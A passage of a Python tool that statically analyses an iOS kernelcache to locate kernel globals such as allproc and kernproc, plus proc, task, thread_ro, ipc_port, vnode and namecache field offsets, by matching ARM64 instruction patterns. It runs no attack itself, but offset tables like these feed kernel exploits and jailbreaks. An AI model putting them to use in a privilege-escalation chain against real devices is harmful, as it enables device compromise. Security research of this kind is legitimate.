#!/usr/bin/env python3
"""Static offset extraction from an Apple iOS fileset kernelcache.

Pure-Python (stdlib + capstone) extractor used by the CI batch pipeline.
It never executes kernel code; every value is derived from the Mach-O fileset,
the optional symbolicator symbol map (from `ipsw kernel symbolicate`), and
pattern probes over com.apple.kernel __TEXT_EXEC.

Output is a JSON-serialisable dict consumed by extract_build.py.
"""
from __future__ import annotations

import hashlib
import re
import struct
import sys
from dataclasses import dataclass, field
from typing import Any

try:
    from capstone import Cs, CS_ARCH_ARM64, CS_MODE_ARM
except Exception as exc:  # pragma: no cover
    raise SystemExit(f"capstone is required (pip install capstone): {exc}")

MH_MAGIC_64 = 0xFEEDFACF
LC_SEGMENT_64 = 0x19
LC_FILESET_ENTRY = 0x80000035
LC_UUID = 0x1B

# AArch64 encodings used by raw word scans
def is_adrp(w: int) -> bool:
    return (w & 0x9F000000) == 0x90000000

def is_addi64(w: int) -> bool:
    return (w & 0xFF800000) == 0x91000000

def is_ldr64(w: int) -> bool:
    return (w & 0xFFC00000) == 0xF9400000

def is_ldr32(w: int) -> bool:
    return (w & 0xFFC00000) == 0xB9400000

def is_str64(w: int) -> bool:
    return (w & 0xFFC00000) == 0xF9000000

def is_str32(w: int) -> bool:
    return (w & 0xFFC00000) == 0xB9000000

def is_ldrh(w: int) -> bool:
    return (w & 0xFFC00000) == 0x79400000

def is_strh(w: int) -> bool:
    return (w & 0xFFC00000) == 0x79000000

def is_ldrb(w: int) -> bool:
    return (w & 0xFFC00000) == 0x39400000

def is_movz32(w: int) -> bool:
    return (w & 0xFF800000) == 0x52800000

def reg(w: int) -> int:
    return w & 31

def rn(w: int) -> int:
    return (w >> 5) & 31

def imm12(w: int) -> int:
    return (w >> 10) & 0xFFF

def sign_extend(v: int, bits: int) -> int:
    sign = 1 << (bits - 1)
    return (v ^ sign) - sign

def adrp_target(pc: int, w: int) -> int:
    immlo = (w >> 29) & 3
    immhi = (w >> 5) & 0x7FFFF
    imm = sign_extend((immhi << 2) | immlo, 21) << 12
    return ((pc & ~0xFFF) + imm) & 0xFFFFFFFFFFFFFFFF

def add_imm(w: int) -> int:
    v = imm12(w)
    if (w >> 22) & 1:
        v <<= 12
    return v


@dataclass
class Segment:
    name: str
    vmaddr: int
    vmsize: int
    fileoff: int
    filesize: int


@dataclass
class Image:
    name: str
    fileoff: int
    vmaddr: int
    segments: list[Segment] = field(default_factory=list)

    def segment(self, name: str) -> Segment:
        for s in self.segments:
            if s.name == name:
                return s
        raise KeyError(f"{self.name}: missing segment {name}")


def _load_commands(blob: bytes, fileoff: int):
    if fileoff < 0 or fileoff + 32 > len(blob):
        raise ValueError(f"Mach-O header out of range at 0x{fileoff:x}")
    magic, _, _, _, ncmds, sizeofcmds, _, _ = struct.unpack_from("<IiiIIIII", blob, fileoff)
    if magic != MH_MAGIC_64:
        raise ValueError(f"not a 64-bit little-endian Mach-O at 0x{fileoff:x}")
    cur = fileoff + 32
    end = cur + sizeofcmds
    if end > len(blob):
        raise ValueError("truncated Mach-O load commands")
    for _ in range(ncmds):
        cmd, cmdsize = struct.unpack_from("<II", blob, cur)
        if cmdsize < 8 or cur + cmdsize > end:
            raise ValueError("invalid Mach-O load command")
        yield cur, cmd, cmdsize
        cur += cmdsize


def _segments(blob: bytes, fileoff: int) -> list[Segment]:
    out = []
    for cur, cmd, _ in _load_commands(blob, fileoff):
        if cmd != LC_SEGMENT_64:
            continue
        name_raw, vmaddr, vmsize, foff, fsize = struct.unpack_from("<16sQQQQ", blob, cur + 8)
        name = name_raw.split(b"\0", 1)[0].decode("ascii", "replace")
        out.append(Segment(name, vmaddr, vmsize, foff, fsize))
    return out


def parse_fileset(blob: bytes) -> tuple[list[Segment], dict[str, Image]]:
    outer = _segments(blob, 0)
    images: dict[str, Image] = {}
    for cur, cmd, cmdsize in _load_commands(blob, 0):
        if cmd != LC_FILESET_ENTRY:
            continue
        vmaddr, fileoff, name_off, _ = struct.unpack_from("<QQII", blob, cur + 8)
        name = blob[cur + name_off:cur + cmdsize].split(b"\0", 1)[0].decode("utf-8", "replace")
        images[name] = Image(name, fileoff, vmaddr, _segments(blob, fileoff))
    if "com.apple.kernel" not in images:
        raise ValueError("fileset has no com.apple.kernel entry")
    return outer, images


def uuid_of(blob: bytes, fileoff: int) -> str | None:
    for cur, cmd, cmdsize in _load_commands(blob, fileoff):
        if cmd == LC_UUID and cmdsize >= 24:
            raw = blob[cur + 8:cur + 24]
            h = raw.hex().upper()
            return f"{h[0:8]}-{h[8:12]}-{h[12:16]}-{h[16:20]}-{h[20:32]}"
    return None


class Kernel:
    def __init__(self, blob: bytes):
        self.blob = blob
        self.outer, self.images = parse_fileset(blob)
        self.kernel = self.images["com.apple.kernel"]
        self.text_exec = self.kernel.segment("__TEXT_EXEC")
        self.code = blob[self.text_exec.fileoff:self.text_exec.fileoff + self.text_exec.filesize]
        self.code_base = self.text_exec.vmaddr
        self.words = memoryview(self.code).cast("I")
        self.md = Cs(CS_ARCH_ARM64, CS_MODE_ARM)
        self.md.skipdata = True

    def read(self, va: int, n: int) -> bytes:
        for s in self.kernel.segments:
            if s.vmaddr <= va and va + n <= s.vmaddr + s.filesize:
                o = s.fileoff + va - s.vmaddr
                return self.blob[o:o + n]
        return b""

    def disasm(self, va: int, n: int) -> list[Any]:
        return list(self.md.disasm(self.read(va, n), va))

    def in_data(self, va: int) -> bool:
        for s in self.kernel.segments:
            if s.vmaddr <= va < s.vmaddr + s.vmsize:
                return s.name not in ("__TEXT_EXEC", "__TEXT_BOOT_EXEC", "__TEXT", "__PRELINK_TEXT")
        return False

    def in_image(self, va: int) -> bool:
        for s in self.kernel.segments:
            if s.vmaddr <= va < s.vmaddr + s.vmsize:
                return True
        return False


def parse_hexish(s: str) -> int | None:
    s = s.strip()
    m = re.search(r"0x([0-9a-fA-F]+)", s)
    if m:
        return int(m.group(1), 16)
    if re.fullmatch(r"-?\d+", s):
        return int(s, 10)
    return None


# ---------------------------------------------------------------------------
# Symbol / pointer probes
# ---------------------------------------------------------------------------

def probe_pinsertchild(k: Kernel, syms: dict[str, int]) -> tuple[dict[str, Any], list[str]]:
    """Derive allproc and kernproc from the pinsertchild function.

    allproc: ADRP+ADD page+imm followed by ADRP same page + LDR [reg,#imm]
    kernproc: ADRP+LDR page+imm compared against the parent proc
    """
    notes: list[str] = []

    def analyze(start: int) -> dict[str, Any]:
        out: dict[str, Any] = {}
        insns = k.disasm(start, 0x500)
        allproc = None
        # allproc insertion materializes the list-head address with ADRP+ADD and
        # loads it with ADRP+LDR of the same page+imm. Newer compilers emit the LDR
        # before the ADD; require the list-insertion tail (str xR,[xD]; str xD,[xR,#8])
        # so unrelated same-page globals are ignored.
        for idx, ins in enumerate(insns):
            m = re.fullmatch(r"add (x\d+), (x\d+), #(0x[0-9a-f]+|\d+)", f"{ins.mnemonic} {ins.op_str}")
            if not m or m.group(1) != m.group(2):
                continue
            r = int(m.group(1)[1:])
            imm = int(m.group(3), 0)
            if not (0 <= imm < 0x1000):
                continue
            page = None
            for q in range(idx - 1, max(-1, idx - 9), -1):
                ma = re.fullmatch(rf"adrp x{r}, #0x([0-9a-f]+)", f"{insns[q].mnemonic} {insns[q].op_str}")
                if ma:
                    page = int(ma.group(1), 16)
                    break
            if page is None:
                continue
            target = page + imm
            if not k.in_data(target):
                continue
            has_ldr = False
            for j in range(max(0, idx - 10), min(len(insns), idx + 12)):
                if j == idx:
                    continue
                ml = re.fullmatch(r"ldr (x\d+), \[(x\d+)(?:, #(0x[0-9a-f]+|\d+))?\]", f"{insns[j].mnemonic} {insns[j].op_str}")
                if not ml:
                    continue
                ldr_imm = int(ml.group(3), 0) if ml.group(3) else 0
                if ldr_imm != imm:
                    continue
                base = int(ml.group(2)[1:])
                for q in range(j - 1, max(-1, j - 9), -1):
                    ma = re.fullmatch(rf"adrp x{base}, #0x([0-9a-f]+)", f"{insns[q].mnemonic} {insns[q].op_str}")
                    if ma:
                        if int(ma.group(1), 16) == page:
                            has_ldr = True
                        break
                if has_ldr:
                    break
            if not has_ldr:
                continue
            reg = f"x{r}"
            tail = insns[idx:idx + 36]
            has_tail = False
            for a, b in zip(tail, tail[1:]):
                ms = re.fullmatch(rf"str (x\d+), \[{reg}(?:, #(?:0x)?0)?\]", f"{a.mnemonic} {a.op_str}")
                if not ms:
                    continue
                ms2 = re.fullmatch(rf"str {reg}, \[{ms.group(1)}, #(?:0x)?8\]", f"{b.mnemonic} {b.op_str}")
                if ms2:
                    has_tail = True
                    break
            if has_tail:
                allproc = target
                break
        if allproc is not None:
            out["allproc"] = allproc

        # kernproc: adrp xR,page; ldr xR,[xR,#imm]; (optional adrp); cmp x19/x20,xR; b.eq
        kernproc = None
        for idx in range(len(insns) - 3):
            a, b = insns[idx], insns[idx + 1]
            m = re.fullmatch(r"adrp (x\d+), #0x([0-9a-f]+)", f"{a.mnemonic} {a.op_str}")
            if not m:
                continue
            r = m.group(1)
            page = int(m.group(2), 16)
            m2 = re.fullmatch(rf"ldr {r}, \[{r}(?:, #0x([0-9a-f]+))?\]", f"{b.mnemonic} {b.op_str}")
            if not m2:
                continue
            target = page + (int(m2.group(1), 16) if m2.group(1) else 0)
            if not k.in_data(target):
                continue
            for j in range(idx + 2, min(len(insns) - 1, idx + 8)):
                c = insns[j]
                if c.mnemonic != "cmp":
                    continue
                ops = [x.strip() for x in c.op_str.split(",")]
                if r in ops and any(op in ("x19", "x20") for op in ops):
                    if any(insns[q].mnemonic == "b.eq" for q in range(j + 1, min(len(insns), j + 3))):
                        kernproc = target
                        break
            if kernproc is not None:
                break
        if kernproc is not None:
            out["kernproc"] = kernproc

        def add(name, val, addr, probe):
            out[name] = {"value": val, "evidence": hex(addr), "probe": probe}

        # p_pid: ldr wR, [x19/x20, #imm]; str wR, [x21, #0x20]
        for idx in range(len(insns) - 1):
            a, b = insns[idx:idx + 2]
            m = re.fullmatch(r"ldr (w\d+), \[(x19|x20), #(0x[0-9a-f]+|\d+)\]", f"{a.mnemonic} {a.op_str}")
            if not m:
                continue
            r = m.group(1)
            m2 = re.fullmatch(rf"str {r}, \[x21, #(0x[0-9a-f]+|\d+)\]", f"{b.mnemonic} {b.op_str}")
            if m2 and int(m2.group(1), 0) == 0x20:
                add("proc_p_pid", int(m.group(3), 0), a.address, "pinsertchild_parent_pid_copy")
                break
        # p_proc_ro: ldr xR,[x19/x20,#imm] followed by a proc_ro range/compare
        for idx, ins in enumerate(insns):
            m = re.fullmatch(r"ldr (x\d+), \[(x19|x20), #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
            if not m:
                continue
            r = m.group(1)
            imm = int(m.group(3), 0)
            if not (0x10 <= imm <= 0x40):
                continue
            window = insns[idx + 1:idx + 9]
            regs = {r}
            for x in window:
                mo = re.fullmatch(r"orr (x\d+), (x\d+), #0x[0-9a-f]+", f"{x.mnemonic} {x.op_str}")
                if mo and mo.group(2) in regs:
                    regs.add(mo.group(1))
            if any(
                x.mnemonic in ("cmp", "ccmp")
                and any(op.strip() in regs for op in x.op_str.split(","))
                for x in window
            ):
                add("proc_p_proc_ro", imm, ins.address, "pinsertchild_proc_ro_compare")
                break
        # p_flag: add xD, x21, #imm ; ... ldclr w?, xD, [xD]
        for idx, ins in enumerate(insns):
            m = re.fullmatch(r"add (x\d+), x21, #(0x[0-9a-f]+|\d+)", f"{ins.mnemonic} {ins.op_str}")
            if not m:
                continue
            rd = m.group(1)
            imm = int(m.group(2), 0)
            if any(x.mnemonic.startswith("ldclr") and f"[{rd}]" in x.op_str for x in insns[idx + 1:idx + 5]):
                add("proc_p_flag", imm, ins.address, "pinsertchild_flag_ldclr")
                break
        # proc_task_alloc: adds xD, x21, #imm (>0x800); beta-1 loads a runtime
        # global instead, so fall back to proc_size + task_size + 0x10 from the
        # type encodings (matches all release builds: 0x770+0x678+0x10=0xdf8).
        for idx, ins in enumerate(insns):
            m = re.fullmatch(r"adds? (x\d+), x21, #(0x[0-9a-f]+|\d+)", f"{ins.mnemonic} {ins.op_str}")
            if m:
                imm = int(m.group(2), 0)
                if imm >= 0x800:
                    add("proc_task_alloc", imm, ins.address, "pinsertchild_proc_task_alloc")
                    break
        if "proc_task_alloc" not in out:
            pe = _parse_encoding(k.blob, b"^{proc=")
            te = _parse_encoding(k.blob, b"^{task=")
            if pe and te:
                add("proc_task_alloc", pe[1] + te[1] + 0x10, start,
                    "type_encoding:proc.task_alloc_size")
        # p_list layout: str x21,[x8]; str x8,[x21,#8] around allproc insertion
        for idx in range(len(insns) - 1):
            a, b = insns[idx:idx + 2]
            if a.mnemonic == "str" and a.op_str.startswith("x21, [x") and b.mnemonic == "str" and re.fullmatch(r"x\d+, \[x21, #8\]", b.op_str):
                add("proc_p_list_le_next", 0, a.address, "pinsertchild_allproc_list_insert")
                add("proc_p_list_le_prev", 8, b.address, "pinsertchild_allproc_list_insert")
                break
        return out

    start = syms.get("pinsertchild")
    if start is not None:
        out = analyze(start)
    else:
        # Beta-1 symbolicator lacks pinsertchild; locate the function by its
        # allproc list-insertion tail (str xR,[xD]; str xD,[xR,#8]) and keep the
        # first candidate that also yields kernproc.
        out = {}
        te = k.kernel.segment("__TEXT_EXEC")
        code = k.blob[te.fileoff:te.fileoff + te.filesize]
        words = [struct.unpack_from("<I", code, i)[0] for i in range(0, len(code) - 3, 4)]
        starts: list[int] = []
        seen: set[int] = set()
        for i in range(len(words) - 1):
            a, b = words[i], words[i + 1]
            if (a & 0xFFC00000) != 0xF9000000 or (b & 0xFFC00000) != 0xF9000000:
                continue
            imm_a, imm_b = ((a >> 10) & 0xFFF) * 8, ((b >> 10) & 0xFFF) * 8
            rt_a, rn_a = a & 0x1F, (a >> 5) & 0x1F
            rt_b, rn_b = b & 0x1F, (b >> 5) & 0x1F
            if not (imm_a == 0 and imm_b == 8 and rt_b == rn_a and rn_b == rt_a):
                continue
            if rt_a == 31 or rn_a == 31:
                continue
            fs = None
            for j in range(i - 1, max(0, i - 0x3000 // 4), -1):
                w = words[j]
                if w in (0xD503237F, 0xDAC1A7FE):
                    fs = te.vmaddr + ((j - 1) if j > 0 and words[j - 1] == 0xD503245F else j) * 4
                    break
                if w == 0xD503245F and j + 1 < len(words) and words[j + 1] in (0xD503237F, 0xDAC1A7FE):
                    fs = te.vmaddr + j * 4
                    break
            if fs is not None and fs not in seen:
                seen.add(fs)
                starts.append(fs)
        for fs in starts:
            cand = analyze(fs)
            if "allproc" in cand and "kernproc" in cand:
                out = cand
                notes.append(f"pinsertchild located by pattern scan at {hex(fs)}")
                break
    if "allproc" not in out:
        notes.append("symbol pinsertchild missing; allproc/kernproc not derived")
    elif "kernproc" not in out:
        notes.append("kernproc pattern not found in pinsertchild")
    return out, notes

def probe_thread_ro(k: Kernel, syms: dict[str, int]) -> tuple[dict[str, Any], list[str]]:
    """Derive thread->thread_ro, thread_ro->proc/task from panic_get_thread_proc_task."""
    notes = []
    out: dict[str, Any] = {}
    start = syms.get("panic_get_thread_proc_task")
    if start is None:
        notes.append("symbol panic_get_thread_proc_task missing; thread_ro offsets skipped")
        return out, notes
    insns = k.disasm(start, 0x200)
    t_tro = None
    t_tro_reg = None
    for idx, ins in enumerate(insns):
        m = re.fullmatch(r"ldr (x\d+), \[(x\d+), #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
        if not m:
            continue
        imm = int(m.group(3), 0)
        if not (0x300 <= imm <= 0x800):
            continue
        rd = m.group(1)
        children = []
        for x in insns[idx + 1:idx + 40]:
            m2 = re.fullmatch(rf"ldr (x\d+), \[{rd}, #(0x[0-9a-f]+|\d+)\]", f"{x.mnemonic} {x.op_str}")
            if m2:
                children.append((int(m2.group(2), 0), x.address))
        if len(children) >= 2:
            t_tro, t_tro_reg = imm, rd
            out["thread_t_tro"] = {"value": imm, "evidence": hex(ins.address), "probe": "panic_get_thread_proc_task_tro_load"}
            for child_imm, addr in children:
                if child_imm == 0x28:
                    out["thread_ro_tro_task"] = {"value": child_imm, "evidence": hex(addr), "probe": "panic_get_thread_proc_task_tro_task"}
                elif child_imm == 0x18:
                    out["thread_ro_tro_proc"] = {"value": child_imm, "evidence": hex(addr), "probe": "panic_get_thread_proc_task_tro_proc"}
            break
    if t_tro is None:
        notes.append("thread_t_tro pattern not found in panic_get_thread_proc_task")
    for name in ("thread_t_tro", "thread_ro_tro_proc", "thread_ro_tro_task"):
        if name not in out:
            notes.append(f"{name} probe not found")
    return out, notes


def probe_proc_fields(k: Kernel, syms: dict[str, int]) -> tuple[dict[str, Any], list[str]]:
    notes = []
    out: dict[str, Any] = {}
    # p_textvp from proc_pidpathinfo_internal: ldr x16,[x0,#imm]; add x17,x0,#imm
    start = syms.get("proc_pidpathinfo_internal")
    if start is not None:
        insns = k.disasm(start, 0x200)
        for idx, a in enumerate(insns):
            m = re.fullmatch(r"ldr x16, \[x0, #(0x[0-9a-f]+|\d+)\]", f"{a.mnemonic} {a.op_str}")
            if not m:
                continue
            imm = int(m.group(1), 0)
            if any(b.mnemonic == "add" and b.op_str == f"x17, x0, #{hex(imm)}" for b in insns[idx + 1:idx + 4]):
                out["proc_p_textvp"] = {"value": imm, "evidence": hex(a.address), "probe": "proc_pidpathinfo_textvp_autda"}
                break
        if "proc_p_textvp" not in out:
            notes.append("proc_p_textvp probe not found")
    else:
        notes.append("symbol proc_pidpathinfo_internal missing; p_textvp skipped")
    # proc_ro->task from proc_ro_ref_task: ldr x8,[x0,#imm]
    start = syms.get("proc_ro_ref_task")
    if start is not None:
        insns = k.disasm(start, 0x80)
        for ins in insns:
            m = re.fullmatch(r"ldr x\d+, \[x0, #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
            if m and int(m.group(1), 0) < 0x40:
                out["proc_ro_pr_task"] = {"value": int(m.group(1), 0), "evidence": hex(ins.address), "probe": "proc_ro_ref_task_task_load"}
                break
        if "proc_ro_pr_task" not in out:
            notes.append("proc_ro_pr_task probe not found")
    else:
        notes.append("symbol proc_ro_ref_task missing; pr_task skipped")
    return out, notes


def probe_task_fields(k: Kernel, syms: dict[str, int]) -> tuple[dict[str, Any], list[str]]:
    notes = []
    out: dict[str, Any] = {}
    start = syms.get("task_create_internal")
    if start is not None:
        insns = k.disasm(start, 0xa00)
        base_reg = None
        size = None
        for idx, ins in enumerate(insns):
            m = re.fullmatch(r"adds (x\d+), (x\d+), #(0x[0-9a-f]+|\d+)", f"{ins.mnemonic} {ins.op_str}")
            if m and 0x400 <= int(m.group(3), 0) <= 0x1000:
                base_reg = m.group(2)
                size = int(m.group(3), 0)
                out["task_size"] = {"value": size, "evidence": hex(ins.address), "probe": "task_create_internal_size_add"}
                break
        if base_reg:
            for idx, ins in enumerate(insns):
                m = re.fullmatch(rf"stp (x\d+), (x\d+), \[{base_reg}, #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
                if m and 0x40 <= int(m.group(3), 0) <= 0x80 and m.group(1) == m.group(2):
                    out["task_threads_next"] = {"value": int(m.group(3), 0), "evidence": hex(ins.address), "probe": "task_create_internal_threads_list_init"}
                    break
            store_imms = set()
            for ins in insns:
                m = re.fullmatch(rf"str (x\d+), \[{base_reg}, #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
                if not m:
                    continue
                imm = int(m.group(2), 0)
                if 0x20 <= imm <= 0x40:
                    out.setdefault("task_map", {"value": imm, "evidence": hex(ins.address), "probe": "task_create_internal_map_store"})
                elif 0x300 <= imm <= 0x500:
                    store_imms.add(imm)
            # task->proc_ro: store immediately after the proc_ro_ref_task call in
            # task_create_internal (bl proc_ro_ref_task ... str xR,[task,#imm]).
            prt = syms.get("proc_ro_ref_task")
            found_ro = False
            if prt is not None:
                for idx, ins in enumerate(insns):
                    if ins.mnemonic == "bl" and ins.op_str == f"#{hex(prt)}":
                        for x in insns[idx + 1:idx + 40]:
                            m = re.fullmatch(rf"str x\d+, \[{base_reg}, #(0x[0-9a-f]+|\d+)\]", f"{x.mnemonic} {x.op_str}")
                            if m and 0x300 <= int(m.group(1), 0) <= 0x500:
                                out["task_proc_ro"] = {"value": int(m.group(1), 0), "evidence": hex(x.address), "probe": "task_create_internal_proc_ro_after_ref_task"}
                                found_ro = True
                                break
                        if found_ro:
                            break
            if not found_ro and store_imms:
                # fallback: the highest-offset pointer store in the task struct
                imm = max(store_imms)
                out["task_proc_ro"] = {"value": imm, "evidence": hex(insns[0].address), "probe": "task_create_internal_proc_ro_store"}
        for name in ("task_map", "task_threads_next", "task_proc_ro"):
            if name not in out:
                notes.append(f"{name} probe not found")
    else:
        notes.append("symbol task_create_internal missing; task fields skipped")
    start = syms.get("task_init")
    if start is not None:
        insns = k.disasm(start, 0x400)
        for idx in range(len(insns) - 2):
            a, b = insns[idx:idx + 2]
            m = re.fullmatch(r"ldr x16, \[x0, #(0x[0-9a-f]+|\d+)\]", f"{a.mnemonic} {a.op_str}")
            if not m:
                continue
            imm = int(m.group(1), 0)
            if b.mnemonic == "cbz" and b.op_str.startswith("x16"):
                # look for add x17,x0,#imm and movk/autda nearby
                win = insns[idx + 2:idx + 6]
                if any(x.mnemonic == "add" and x.op_str == f"x17, x0, #{hex(imm)}" for x in win):
                    out["task_itk_space"] = {"value": imm, "evidence": hex(a.address), "probe": "task_init_itk_space_autda"}
                    break
        if "task_itk_space" not in out:
            notes.append("task_itk_space probe not found")
    else:
        notes.append("symbol task_init missing; itk_space skipped")
    return out, notes


def probe_ipc_port(k: Kernel, syms: dict[str, int]) -> tuple[dict[str, Any], list[str]]:
    notes = []
    out: dict[str, Any] = {}
    start = syms.get("mach_port_kobject_description_from_user")
    if start is None:
        notes.append("symbol mach_port_kobject_description_from_user missing; ipc_port skipped")
        return out, notes
    insns = k.disasm(start, 0x400)
    cands = []
    for idx, ins in enumerate(insns):
        m = re.fullmatch(r"ldr x16, \[x17, #(0x[0-9a-f]+|\d+)\]!", f"{ins.mnemonic} {ins.op_str}")
        if not m:
            continue
        imm = int(m.group(1), 0)
        win = insns[idx + 1:idx + 6]
        if any(x.mnemonic == "autda" for x in win):
            cands.append((imm, ins.address))
    uniq = sorted(set(x[0] for x in cands))
    if len(uniq) == 1:
        out["ipc_port_ip_kobject"] = {"value": uniq[0], "evidence": hex(cands[0][1]), "probe": "mach_port_kobject_ipc_port_autda"}
    else:
        notes.append(f"ipc_port_ip_kobject candidates={[hex(x) for x in uniq]}")
    return out, notes


def probe_vnode_fields(k: Kernel, syms: dict[str, int]) -> tuple[dict[str, Any], list[str]]:
    notes = []
    out: dict[str, Any] = {}
    start = syms.get("vnode_getname_printable")
    if start is not None:
        for ins in k.disasm(start, 0x80):
            m = re.fullmatch(r"ldr x\d+, \[x19, #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
            if m:
                imm = int(m.group(1), 0)
                if 0x80 <= imm <= 0x100:
                    out["vnode_v_name"] = {"value": imm, "evidence": hex(ins.address), "probe": "vnode_getname_printable_name_load"}
                    break
        if "vnode_v_name" not in out:
            notes.append("vnode_v_name probe not found")
    else:
        notes.append("symbol vnode_getname_printable missing; v_name skipped")
    start = syms.get("vnode_rele_internal")
    if start is not None:
        for ins in k.disasm(start, 0x300):
            m = re.fullmatch(r"ldr x16, \[x17, #(0x[0-9a-f]+|\d+)\]!", f"{ins.mnemonic} {ins.op_str}")
            if m and int(m.group(1), 0) >= 0xb0:
                out["vnode_v_mount"] = {"value": int(m.group(1), 0), "evidence": hex(ins.address), "probe": "vnode_rele_internal_mount_autda"}
                break
        if "vnode_v_mount" not in out:
            notes.append("vnode_v_mount probe not found")
    else:
        notes.append("symbol vnode_rele_internal missing; v_mount skipped")
    start = syms.get("vnode_ref_ext")
    if start is not None:
        insns = k.disasm(start, 0x1b0)
        # v_iocount: ldr wR,[x19,#imm]; cmp wR,#0 ; then v_usecount next
        count_offs = []
        for idx in range(len(insns) - 1):
            a, b = insns[idx:idx + 2]
            m = re.fullmatch(r"ldr (w\d+), \[x19, #(0x[0-9a-f]+|\d+)\]", f"{a.mnemonic} {a.op_str}")
            if m and b.mnemonic == "cmp" and b.op_str == f"{m.group(1)}, #0":
                count_offs.append((int(m.group(2), 0), a.address))
        if len(count_offs) >= 2:
            out["vnode_v_iocount"] = {"value": count_offs[0][0], "evidence": hex(count_offs[0][1]), "probe": "vnode_ref_ext_iocount_check"}
            out["vnode_v_usecount"] = {"value": count_offs[1][0], "evidence": hex(count_offs[1][1]), "probe": "vnode_ref_ext_usecount_check"}
        for idx in range(len(insns) - 2):
            a, b, c = insns[idx:idx + 3]
            m = re.fullmatch(r"ldr (w\d+), \[x19, #(0x[0-9a-f]+|\d+)\]", f"{a.mnemonic} {a.op_str}")
            if not m:
                continue
            r = m.group(1)
            imm = int(m.group(2), 0)
            parts = b.op_str.split(", ")
            if b.mnemonic == "add" and len(parts) == 3 and parts[1] == r and parts[2] == "#1" and c.mnemonic == "str" and c.op_str.startswith("w") and f"[x19, #{hex(imm)}]" in c.op_str:
                out.setdefault("vnode_v_writecount", {"value": imm, "evidence": hex(a.address), "probe": "vnode_ref_ext_writecount_inc"})
        rmw_cands = []
        for idx, a in enumerate(insns):
            m = re.fullmatch(r"ldr (w\d+), \[x19, #(0x[0-9a-f]+|\d+)\]", f"{a.mnemonic} {a.op_str}")
            if not m:
                continue
            imm = int(m.group(2), 0)
            win = insns[idx + 1:idx + 30]
            if not any(b.mnemonic == "str" and b.op_str.endswith(f"[x19, #{hex(imm)}]") for b in win):
                continue
            # exclude the writecount/kusecount increment pattern (add w?,w?,#1; str)
            has_inc = any(
                b.mnemonic == "add" and b.op_str.endswith(", #1") and
                any(c.mnemonic == "str" and c.op_str.endswith(f"[x19, #{hex(imm)}]") for c in win[win.index(b) + 1:win.index(b) + 3])
                for b in win
            )
            rmw_cands.append((imm, a.address, has_inc))
        non_inc = [(imm, addr2) for imm, addr2, inc in rmw_cands if not inc and imm != out.get("vnode_v_writecount", {}).get("value")]
        if non_inc:
            imm, addr2 = non_inc[0]
            out["vnode_v_flag"] = {"value": imm, "evidence": hex(addr2), "probe": "vnode_ref_ext_flag_rmw"}
        for name in ("vnode_v_iocount", "vnode_v_usecount", "vnode_v_writecount", "vnode_v_flag"):
            if name not in out:
                notes.append(f"{name} probe not found")
    else:
        notes.append("symbol vnode_ref_ext missing; vnode counters skipped")
    # vnode_v_parent / vnode_v_data: tiny getter/setter accessor pairs
    # [bti c;] ldr x0,[x0,#imm]; ret; [bti c;] str x1/xzr,[x0,#imm]; ret
    # (older arm64e kernels omit the bti c landing pads on these leaf functions)
    w = k.words
    n = len(w)
    accessors: dict[int, int] = {}
    for i in range(n - 4):
        j = i + 1 if w[i] == 0xD503245F else i
        if j + 3 >= n:
            continue
        a, b = w[j], w[j + 1]
        if (a & 0xFFC00000) != 0xF9400000 or reg(a) != 0 or rn(a) != 0:
            continue
        if b != 0xD65F03C0:
            continue
        q = j + 2
        if w[q] == 0xD503245F:
            q += 1
        if q + 1 >= n:
            continue
        d, e = w[q], w[q + 1]
        if e != 0xD65F03C0:
            continue
        imm = imm12(a) * 8
        if (d & 0xFFC00000) != 0xF9000000 or rn(d) != 0 or reg(d) not in (1, 31) or imm12(d) * 8 != imm:
            continue
        accessors.setdefault(imm, k.code_base + j * 4)
    vn = out.get("vnode_v_name", {}).get("value")
    vm = out.get("vnode_v_mount", {}).get("value")
    if isinstance(vn, int):
        cand = vn + 8
        if cand in accessors:
            out["vnode_v_parent"] = {"value": cand, "evidence": hex(accessors[cand]), "probe": "vnode_accessor_pair:parent=v_name+8"}
        else:
            notes.append(f"vnode_v_parent accessor pair not found (expected {hex(cand)})")
    if isinstance(vm, int):
        cand = vm + 8
        if cand in accessors:
            out["vnode_v_data"] = {"value": cand, "evidence": hex(accessors[cand]), "probe": "vnode_accessor_pair:data=v_mount+8"}
        else:
            notes.append(f"vnode_v_data accessor pair not found (expected {hex(cand)})")
    return out, notes


def probe_namecache(k: Kernel, syms: dict[str, int]) -> tuple[dict[str, Any], list[str]]:
    notes = []
    out: dict[str, Any] = {}
    start = syms.get("cache_enter_locked")
    if start is None:
        notes.append("symbol cache_enter_locked missing; namecache skipped")
        return out, notes
    insns = k.disasm(start, 0x600)
    # stp xA,xB,[xN,#imm] ; str w?,[xN,#imm+0x10] ; str x3,[xN,#imm+0x18]
    for idx in range(len(insns) - 1):
        a, b = insns[idx:idx + 2]
        m = re.fullmatch(r"stp (x\d+), (x\d+), \[(x\d+), #(0x[0-9a-f]+|\d+)\]", f"{a.mnemonic} {a.op_str}")
        if not m:
            continue
        base = m.group(3)
        imm = int(m.group(4), 0)
        if not (0x40 <= imm <= 0x60):
            continue
        win = insns[idx + 1:idx + 12]
        has_hash = any(x.mnemonic == "str" and re.fullmatch(rf"w\d+, \[{base}, #{hex(imm + 0x10)}\]", x.op_str) for x in win)
        has_name = any(x.mnemonic == "str" and re.fullmatch(rf"x\d+, \[{base}, #{hex(imm + 0x18)}\]", x.op_str) for x in win)
        if has_hash and has_name:
            out["namecache_nc_dvp"] = {"value": imm, "evidence": hex(a.address), "probe": "cache_enter_locked_dvp_vp_pair"}
            out["namecache_nc_vp"] = {"value": imm + 8, "evidence": hex(a.address), "probe": "cache_enter_locked_dvp_vp_pair"}
            out["namecache_nc_name"] = {"value": imm + 0x18, "evidence": hex(a.address), "probe": "cache_enter_locked_name_store"}
            break
    if "namecache_nc_vp" not in out:
        notes.append("namecache nc_vp/dvp/name probe not found")
    # vnode ncchildren head / nclinks head: pre-index list-head loads in cache_enter_locked
    for ins in insns:
        m = re.fullmatch(r"ldr x\d+, \[x\d+, #(0x[0-9a-f]+|\d+)\]!", f"{ins.mnemonic} {ins.op_str}")
        if not m:
            continue
